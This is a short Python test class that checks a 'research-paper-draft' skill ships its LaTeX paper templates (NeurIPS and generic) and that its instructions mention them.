class TestTemplateAvailability:
    """Verify LaTeX templates are accessible from the skill directory."""

    def test_templates_accessible_from_paper_draft_skill_path(self, registry):
        """Paper Draft owns its bundled paper templates."""
        draft = registry.get("research-paper-draft")
        templates_dir = draft.path / "templates" / "paper"
        assert templates_dir.is_dir(), f"Templates dir not found at {templates_dir}"

    def test_neurips_template_accessible(self, registry):
        draft = registry.get("research-paper-draft")
        neurips = (
            draft.path / "templates" / "paper" / "NeurIPS" / "neurips.tex"
        )
        assert neurips.is_file()

    def test_generic_template_accessible(self, registry):
        draft = registry.get("research-paper-draft")
        generic = draft.path / "templates" / "paper" / "generic" / "generic.tex"
        assert generic.is_file()

    def test_paper_draft_instructions_mention_templates(self, registry):
        instr = registry.get("research-paper-draft").instructions
        assert "neurips" in instr.lower() or "template" in instr.lower()
